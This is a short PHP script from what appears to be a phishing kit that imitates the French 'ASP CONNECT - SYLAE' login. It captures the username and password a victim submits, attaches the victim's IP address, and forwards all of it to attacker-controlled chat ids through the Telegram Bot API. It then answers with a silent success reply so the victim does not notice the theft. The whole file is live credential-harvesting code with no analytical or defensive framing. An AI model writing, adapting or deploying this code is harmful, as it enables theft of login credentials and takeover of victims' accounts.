<?php

error_reporting(0);
session_start();
include("./config.php");
include("./functions.php");

$ip = ip();

if (isset($_POST['thnus']) && isset($_POST['thnpw'])) {

    $text = urlencode("
🇫🇷 <b>ASP CONNECT - SYLAE</b> - $ip

👤 Identifiant : <code>" . $_POST['thnus'] . "</code>
🔐 Mot de passe : <code>" . $_POST['thnpw'] . "</code>
    ");

    foreach ($chat_ids as $id) {
        $link = "https://api.telegram.org/bot$bot/sendMessage?parse_mode=html&chat_id=$id&text=$text";
        requested($link);
    }
   
    header('Content-Type: application/json');
    echo json_encode(['success' => true]);
    exit;
}

